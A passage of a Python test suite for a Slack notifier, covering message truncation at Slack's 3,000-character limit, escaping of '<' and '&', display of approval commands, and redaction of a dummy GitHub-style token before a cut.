    assert mrkdwn(payload) == ["FYI"]
    assert tracked == []


@pytest.mark.asyncio
async def test_a_cut_message_says_how_much_was_cut(storage, slack, monkeypatch):
    slack.clear()
    await SlackNotifier().send_message("a" * 5000)
    [payload] = slack
    [section] = mrkdwn(payload)
    kept = len(section) - len(section.lstrip("a"))
    assert len(section) <= 3000
    assert section == "a" * kept + f"\n…[truncated {5000 - kept} characters]…"


@pytest.mark.asyncio
async def test_a_cut_message_fills_the_limit(storage, slack, monkeypatch):
    slack.clear()
    await SlackNotifier().send_message("a" * 3001)
    [payload] = slack
    # The note is sized for the longest count first, so a shorter count leaves two spare characters.
    assert mrkdwn(payload) == ["a" * 2970 + "\n\u2026[truncated 31 characters]\u2026"]


@pytest.mark.asyncio
@pytest.mark.parametrize("char", ["a", "<", "&"])
@pytest.mark.parametrize("length", [3000, 3001])
async def test_a_message_is_cut_only_when_it_does_not_fit(storage, slack, monkeypatch, length, char):
    message = _escaped_length(char, length)
    slack.clear()
    await SlackNotifier().send_message(message)
    [payload] = slack
    [section] = mrkdwn(payload)
    if length <= 3000:
        assert section == escaped(message)
    else:
        assert len(section) <= 3000 and "[truncated " in section


@pytest.mark.asyncio
@pytest.mark.parametrize("char", ["a", "<", "&"])
@pytest.mark.parametrize("length, whole", [(2975, True), (2976, False)])
async def test_the_longest_command_that_fits_can_be_approved(storage, slack, monkeypatch, length, whole, char):
    # The limit counts escaped characters: `<` takes four, `&` five.
    command = _escaped_length(char, length)
    slack.clear()
    await SlackNotifier().send_message("hi", requires_approval=True, approval_command=command)
    [payload] = slack
    pending = _pending_text(payload)
    if whole:
        assert pending == f"*Pending command:*\n```{escaped(command)}```" and len(pending) == 3000
        # 2,975 plain characters are shown whole but are too many bytes for a button value.
        assert _button_commands(payload) == ([] if char == "a" else [command, command])
    else:
        assert len(pending) <= 3000 and _button_commands(payload) == []


@pytest.mark.asyncio
async def test_a_cut_never_leaves_part_of_a_secret(storage, slack, monkeypatch):
    # Text is redacted before it is cut, so a token straddling a cut is redacted whole.
    body = "abcdefghijklmnopqrstuvwx"
    token = "gh" + "p_" + body
    for padding in range(2850, 3000):
        text = "x" * padding + " " + token + " " + "y" * 200
        slack.clear()
        await SlackNotifier().send_message(text, requires_approval=True, approval_command=text)
        [payload] = slack
        assert not any(token[:8] in posted for posted in mrkdwn(payload)), padding
